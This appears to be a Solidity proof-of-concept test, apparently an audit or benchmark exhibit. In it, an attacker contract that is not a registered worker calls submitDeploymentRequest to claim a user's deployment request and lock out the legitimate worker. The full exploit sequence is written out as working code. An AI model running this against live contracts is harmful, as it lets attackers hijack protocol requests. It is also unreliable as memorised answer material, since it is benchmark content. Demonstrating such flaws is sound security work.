// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract UnregisteredWorker_149_L02_r1 {
    function claim(address blueprint, bytes32 projectId, bytes32 requestID) external {
        (bool ok,) = blueprint.call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestID)
        );
        require(ok, "claim failed");
    }
}

contract Exploit_149_L02_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function _probeSubmit(address worker, bytes32 pid, bytes32 req) private returns (bool) {
        vm.startPrank(worker);
        bool ok = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        vm.stopPrank();
        return ok;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xB0B);
        address worker = workerAddress;

        _victim(user);
        _protocol(address(blueprint));

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        bytes32 reqA = _createRequest(user, pidA);
        bytes32 reqB = _createRequest(user, pidB);

        bool okBefore = _probeSubmit(worker, pidA, reqA);
        assertTrue(okBefore, "legitimate worker should claim before attack");

        UnregisteredWorker_149_L02_r1 attacker = new UnregisteredWorker_149_L02_r1{salt: bytes32(uint256(0x1234))}();
        _attacker(address(attacker));

        attacker.claim(address(blueprint), pidB, reqB);

        bool okAfter = _probeSubmit(worker, pidB, reqB);
        assertFalse(okAfter, "legitimate worker should be blocked after attacker claim");
    }
}
